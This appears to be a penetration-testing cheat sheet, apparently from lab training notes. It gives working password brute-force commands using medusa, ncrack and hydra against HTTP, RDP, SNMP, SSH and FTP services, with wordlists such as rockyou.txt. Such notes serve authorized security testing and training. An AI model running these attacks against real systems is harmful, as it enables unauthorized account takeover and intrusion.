## Goals
* To use prepared password file and brute force network services such as HTTP, SSH, FTP...

## HTTP Brute force
Attack on htaccess protected web directory
* `medusa -h victim-ip -u admin -P password-file.txt -M http -m DIR:/admin -T 10`

## RDP Brute force
Attack on Windows RDP
* `ncrack -vv --user offsec -P password-file.txt rdp://victim-ip`

## SNMP Brute Force
Attack on SNMP. Can be use for other protocols
* `hydra -P password-file.txt -v victim-ip snmp`

## SSH Brute Force
Attack on SSH
* `hydra -l root -P password-file.txt victim-ip ssh`

## FTP Brute Force
* Single user and 10 threads: `medusa -h 10.11.1.116 -u root -P /usr/share/wordlists/rockyou.txt -M ftp -t 10`
* Multiple users and passwords: `medusa -h 192.168.1.108 -U user.txt -P pass.txt -M ftp`